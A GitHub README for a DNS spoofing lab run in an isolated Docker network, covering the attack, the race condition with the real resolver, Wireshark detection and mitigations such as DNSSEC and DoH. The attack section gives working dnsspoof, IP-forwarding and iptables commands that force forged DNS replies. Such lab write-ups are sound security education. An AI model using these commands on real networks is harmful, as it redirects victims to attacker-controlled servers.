# 🕵️ DNS Spoofing Attack & Detection Lab

![Status](https://img.shields.io/badge/Status-Complete-success)
![Platform](https://img.shields.io/badge/Platform-Kali%20Linux-557C94?logo=kalilinux&logoColor=white)
![Tool](https://img.shields.io/badge/Tool-Wireshark-1679A7?logo=wireshark&logoColor=white)
![Tool](https://img.shields.io/badge/Tool-dnsspoof%20(dsniff)-red)
![Env](https://img.shields.io/badge/Env-Docker-2496ED?logo=docker&logoColor=white)
![Focus](https://img.shields.io/badge/Focus-Blue%20Team%20%7C%20Detection-blue)
![License](https://img.shields.io/badge/License-MIT-green)

> A hands-on lab demonstrating a **DNS spoofing attack** (forging DNS responses to redirect a victim) in an isolated Docker network, then **detecting and mitigating** it — covering both the offensive and defensive sides, with a real look at the **race condition** that makes DNS spoofing tricky.

---

## ⚠️ Ethical Notice

> This lab was performed entirely inside an **isolated Docker network** on my own Kali Linux machine. No real, production, university, or third-party network, user, or DNS server was targeted at any stage.
> DNS spoofing against systems you do not own or are not authorized to test is **illegal** (Sri Lanka **Computer Crimes Act No. 24 of 2007**) and unethical. This project exists **solely for defensive education**.

---

## 📋 Table of Contents
1. [Objective](#-objective)
2. [Background: How DNS Spoofing Works](#-background-how-dns-spoofing-works)
3. [Lab Environment](#️-lab-environment)
4. [Part 1 — Baseline (Normal DNS)](#-part-1--baseline-normal-dns)
5. [Part 2 — The DNS Spoofing Attack](#-part-2--the-dns-spoofing-attack)
6. [Part 3 — The Race Condition (Real-World Insight)](#-part-3--the-race-condition-real-world-insight)
7. [Part 4 — Detection](#-part-4--detection)
8. [Part 5 — Mitigation & Defense](#-part-5--mitigation--defense)
9. [Key Takeaways](#-key-takeaways)
10. [Skills Demonstrated](#-skills-demonstrated)

---

## 🎯 Objective

To demonstrate how an attacker can forge DNS responses to redirect a victim to a fake IP, and — more importantly — how a defender can **detect** the forgery and **defend** against it.

**Learning goals:**
- Understand DNS resolution and why forged responses are accepted
- Launch a DNS spoofing attack with `dnsspoof` in a controlled lab
- Observe the forged DNS response at the packet level in Wireshark
- Understand the **race condition** at the heart of DNS spoofing
- Apply mitigations: DNSSEC, DoH/DoT, and Layer-2 protections

---

## 🧠 Background: How DNS Spoofing Works

DNS translates names (`example.com`) into IP addresses. The weakness: a classic DNS reply has **no authentication** — a client accepts the **first response** that matches its query ID and port, no matter who actually sent it.

An attacker on the path abuses this by **forging a DNS response** that arrives before the real one:

```
Victim asks:   "What is the IP for example.com?"
Attacker says: "It's 172.18.0.1!"  (a lie — the attacker's server)
  → victim caches the fake IP → visits the attacker instead of the real site
```

![DNS normal vs spoofing diagram](images/01-dns-theory-diagram.png)

---

## 🖥️ Lab Environment

Built with **Docker** — a safe, self-contained "network in a box" on one Kali machine.

| Role | What | IP | Purpose |
|------|------|-----|---------|
| **Attacker** | Kali Linux (host) | 172.18.0.1 | Runs dnsspoof; is the network gateway |
| **Victim** | `nicolaka/netshoot` container | 172.18.0.20 | Makes DNS queries; gets poisoned answers |
| **Network** | Docker bridge `arplab` | 172.18.0.0/24 | Isolated virtual LAN |

**Setup commands:**
```bash
# Isolated network
sudo docker network create --subnet=172.18.0.0/24 arplab

# Victim — uses external DNS (8.8.8.8) so queries travel through the attacker
sudo docker run -dit --name victim --net arplab --ip 172.18.0.20 \
     --dns=8.8.8.8 --cap-add=NET_ADMIN nicolaka/netshoot
```

> **Why Docker?** Fully isolated from the real LAN and internet — the attack can never escape the lab. The containers use the pre-built `netshoot` image (networking tools included), and Kali itself is the attacker.

---

## 🟢 Part 1 — Baseline (Normal DNS)

Before attacking, confirm what a **real** lookup returns:
```bash
sudo docker exec victim nslookup example.com
```

The victim resolves `example.com` to its **real** public IPs (e.g., `104.20.23.154`, `172.66.147.243`). This is the "before" value.

![Baseline DNS resolution showing real IP](images/02-baseline-dns.png)

---

## 🔴 Part 2 — The DNS Spoofing Attack

**1. Find the docker bridge interface:**
```bash
ip -br a | grep 172.18.0.1      # e.g. br-acb8b0811c63
```

**2. Create the fake DNS mapping** (point `example.com` at the attacker):
```bash
echo "172.18.0.1 example.com" > /tmp/dnsspoof-host.txt
```

**3. Enable IP forwarding:**
```bash
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward
```

**4. Launch dnsspoof on the bridge:**
```bash
sudo dnsspoof -i br-acb8b0811c63 -f /tmp/dnsspoof-host.txt
```

![dnsspoof running and catching queries](images/03-dnsspoof-running.png)

dnsspoof immediately catches the victim's queries:
```
dnsspoof: listening on br-acb8b0811c63 [udp dst port 53 and not src 172.18.0.1]
172.18.0.20.51062 > 8.8.8.8.53:  A? example.com
```

---

## 🏁 Part 3 — The Race Condition (Real-World Insight)

At first, the victim **still received the real IP** — even though dnsspoof was catching the queries. This exposes the core truth of DNS spoofing: **it is a race.**

```
Victim's query → passes through the attacker (gateway)
  ├─ dnsspoof sends a FORGED reply (172.18.0.1)
  └─ the attacker also FORWARDS the real query → 8.8.8.8 sends the REAL reply
  → whichever reply arrives FIRST wins
```

Because IP forwarding was on, the **real reply from Google won the race**. To win reliably, the real server was blocked so dnsspoof became the only responder:

```bash
sudo iptables -I FORWARD -p udp --dport 53 -j DROP
```

Now the lookup returns the **forged IP**:
```bash
sudo docker exec victim nslookup example.com 8.8.8.8
# Name:    example.com
# Address: 172.18.0.1   ← SPOOFED
```

![Spoofed DNS result showing fake IP 172.18.0.1](images/04-spoofed-dns-result.png)

> **Why this matters:** Real attackers don't rely on dnsspoof alone — they first gain a full **MITM position (ARP spoofing)** to control the path, or **DoS the real resolver**, so their forged reply always wins. The race condition is *why* DNS spoofing is usually paired with other attacks.

*(Note: dnsspoof only forges **A/IPv4** records, so **AAAA/IPv6** queries time out while the real server is blocked — visible in the capture as repeated unanswered AAAA queries.)*

---

## 🔍 Part 4 — Detection

Captured on the docker bridge in Wireshark with the filter:
```
dns
```

![Wireshark showing the forged DNS response](images/05-wireshark-dns-spoof.png)

The forged response is caught in the packet list:
```
8.8.8.8 → 172.18.0.20   Standard query response A example.com A 172.18.0.1
```

**Detection signatures:**
- 🚩 A **public domain** (`example.com`) resolving to a **private IP** (`172.18.0.1`) — a legit domain would never point to a `172.16–31.x.x` address.
- 🚩 The response arrives **suspiciously fast** / from an unexpected path.
- 🚩 Repeated **unanswered AAAA queries** (the attacker only forged IPv4).

---

## 🛡️ Part 5 — Mitigation & Defense

| Defense | How it stops DNS spoofing |
|---------|---------------------------|
| **DNSSEC** | DNS responses are **cryptographically signed** → a forged reply fails the signature check and is rejected |
| **DoH / DoT** (DNS over HTTPS/TLS) | DNS queries/responses are **encrypted** → the attacker can't read or forge them |
| **Static `/etc/hosts`** | pin critical domains locally → no DNS query to intercept |
| **Prevent the MITM** (DAI + DHCP snooping) | DNS spoofing usually rides on **ARP spoofing** → securing Layer 2 stops it upstream |

> **The key link:** DNS spoofing almost always needs a **MITM position first** (ARP spoofing). So the Layer-2 defenses from my [ARP Spoofing lab](https://github.com/lowamina/ARP-Spoofing-Attack-Detection) (Dynamic ARP Inspection) **also** protect against DNS spoofing. Combined with **encryption (DoH/DoT/DNSSEC)**, the forgery becomes useless even if intercepted.

---

## 💡 Key Takeaways

- **Classic DNS has no authentication** — clients accept the first matching reply, so a forged response is trusted.
- **DNS spoofing is a race** — the forged reply must beat the real one; attackers ensure this with MITM or by blocking the real resolver.
- **Detection relies on anomalies** — a public domain resolving to a private IP is the clearest fingerprint.
- **Defense is layered** — encryption (DNSSEC/DoH/DoT) makes forgery impossible to accept, and Layer-2 protection (DAI) stops the MITM that enables it.

---

## 🧰 Skills Demonstrated

`DNS` · `DNS Spoofing` · `Man-in-the-Middle (On-Path) Attacks` · `Packet Analysis (Wireshark)` · `Kali Linux` · `Docker` · `Network Security` · `Threat Detection` · `Blue Team Defense`

---

## 📂 Repository Structure
```
dns-spoofing-detection-lab/
├── README.md
├── LICENSE
└── images/
    ├── 01-dns-theory-diagram.png
    ├── 02-baseline-dns.png
    ├── 03-dnsspoof-running.png
    ├── 04-spoofed-dns-result.png
    └── 05-wireshark-dns-spoof.png
```

---

## 🧹 Cleanup
```bash
sudo iptables -D FORWARD -p udp --dport 53 -j DROP
sudo docker rm -f victim
sudo docker network rm arplab
echo 0 | sudo tee /proc/sys/net/ipv4/ip_forward
```

---

*Lab completed by **Lowamina Pigera** · [GitHub: @lowamina](https://github.com/lowamina)*
